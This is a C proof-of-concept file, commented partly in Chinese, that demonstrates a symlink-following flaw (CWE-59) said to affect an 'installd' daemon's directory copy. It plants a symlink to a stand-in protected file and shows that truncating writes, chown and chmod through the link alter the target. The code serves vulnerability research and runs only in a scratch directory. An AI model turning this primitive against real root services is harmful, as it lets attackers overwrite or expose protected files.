/* Primitive demonstration for installd_copydir_dest_symlink (CWE-59).
 *
 * This is NOT a driver against installd — that daemon runs as root and is driven
 * over IPC, which cannot be reproduced in an isolated harness. What this program
 * demonstrates is the primitive the case rests on: the exact three operations
 * CopyDir performs on its destination path all follow a pre-existing symlink.
 *
 *   CopyFile        -> std::ofstream out(destinationFile)   (truncates, follows)
 *   ChangeFileAttr  -> chown(filePath, uid, gid)            (follows)
 *   CopyDir         -> chmod(destPath, mode)                (follows)
 *
 * Here the same three system calls are applied to a symlink planted at the
 * destination and you can watch the *target* file change.
 *
 * Build: cc -O1 -o poc_symlink poc.c
 * Run:   ./poc_symlink        (in a scratch directory)
 *
 * Expected: the target file loses its content, and its mode changes. That is
 * what installd would do to the symlink target as root.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <unistd.h>

static void show(const char *label, const char *path)
{
    struct stat st;
    char buf[64] = {0};
    int fd = open(path, O_RDONLY);
    ssize_t n = (fd >= 0) ? read(fd, buf, sizeof(buf) - 1) : -1;
    if (fd >= 0) {
        close(fd);
    }
    if (stat(path, &st) != 0) {
        printf("%-22s stat failed: %s\n", label, strerror(errno));
        return;
    }
    printf("%-22s mode=%04o size=%lld content=\"%.*s\"\n", label,
           (unsigned)(st.st_mode & 07777), (long long)st.st_size,
           n > 0 ? (int)n : 0, buf);
}

int main(void)
{
    const char *dir = "./wt_symlink_demo";        /* 应用可写的目的目录 */
    char target[256], link[256], src[256];
    /* 受保护文件在目录之外；用绝对路径，避免相对链接按链接所在目录解析 */
    {
        char cwd[200];
        if (getcwd(cwd, sizeof(cwd)) == NULL) { perror("getcwd"); return 1; }
        snprintf(target, sizeof(target), "%s/wt_symlink_target.conf", cwd);
    }
    snprintf(link, sizeof(link), "%s/payload.txt", dir);
    snprintf(src, sizeof(src), "%s/payload.src", dir);

    if (mkdir(dir, 0755) != 0 && errno != EEXIST) {
        perror("mkdir");
        return 1;
    }
    /* 目标文件：模拟受保护的文件 */
    int fd = open(target, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { perror("open target"); return 1; }
    write(fd, "PROTECTED-CONTENT", 17);
    close(fd);

    /* 攻击者预置的符号链接，指向目标 */
    unlink(link);
    if (symlink(target, link) != 0) { perror("symlink"); return 1; }

    /* 待拷贝的源文件 */
    fd = open(src, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    if (fd < 0) { perror("open src"); return 1; }
    write(fd, "X", 1);
    close(fd);

    printf("--- 前置状态 ---\n");
    show("target", target);
    show("dest(symlink)", link);

    /* ① CopyFile：ofstream 语义 = O_WRONLY|O_CREAT|O_TRUNC，跟随链接 */
    int out = open(link, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (out >= 0) {
        write(out, "X", 1);
        close(out);
    }

    /* ② ChangeFileAttr：chown 按路径，跟随链接。非 root 下 chown 到自身是允许的 */
    (void)chown(link, getuid(), getgid());

    /* ③ chmod 按路径，跟随链接 */
    (void)chmod(link, 0666);

    printf("--- 三步之后 ---\n");
    show("target", target);
    show("dest(symlink)", link);

    printf("\n如果 target 的内容被截断、mode 变成 0666，说明三步全部作用在链接目标上——\n"
           "installd 以 root 执行同样序列时，改动的是任意指定的文件。\n");
    return 0;
}
